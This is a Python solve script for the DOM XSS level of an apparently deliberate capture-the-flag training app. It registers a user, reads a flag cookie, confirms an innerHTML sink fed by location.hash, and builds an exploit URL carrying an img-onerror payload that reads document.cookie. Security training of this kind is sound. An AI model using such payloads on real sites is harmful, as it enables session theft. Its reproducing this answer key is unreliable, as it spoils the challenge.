#!/usr/bin/env python3
"""
n0h4ts Hub — Level 3 (DOM XSS) solve script.
Confirms the vulnerable innerHTML sink in the server-rendered JS.
DOM XSS executes client-side only — this script verifies the source
contains the sink and constructs the exploit URL.
"""

import requests
import random
import string
import re
import sys
from urllib.parse import quote

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:9901"

s = requests.Session()

username = "solver_" + "".join(random.choices(string.ascii_lowercase, k=6))
password = "solvepass1"

r = s.post(f"{BASE}/api/auth/register", json={"username": username, "password": password})
r.raise_for_status()
print(f"[+] Registered as {username}")

flag_cookie = s.cookies.get("_k3")
print(f"[+] Flag 3 (from _k3 cookie): {flag_cookie}")

# Fetch the spotlight page and confirm the innerHTML sink
r = s.get(f"{BASE}/spotlight")
if "innerHTML" in r.text and "location.hash" in r.text:
    print(f"[+] Confirmed: innerHTML sink with location.hash found in page source")

    # Extract the vulnerable lines
    for line in r.text.splitlines():
        if "innerHTML" in line or "location.hash" in line:
            print(f"    {line.strip()}")

# The exploit URL (open this in a browser to trigger the XSS)
payload = "<img src onerror=alert(document.cookie)>"
exploit_url = f"{BASE}/spotlight#{quote(payload)}"
print(f"\n[+] Exploit URL (open in browser):")
print(f"    {exploit_url}")
print(f"\n[!] Note: DOM XSS executes client-side. The flag will appear in an")
print(f"    alert box when this URL is opened in a browser.")
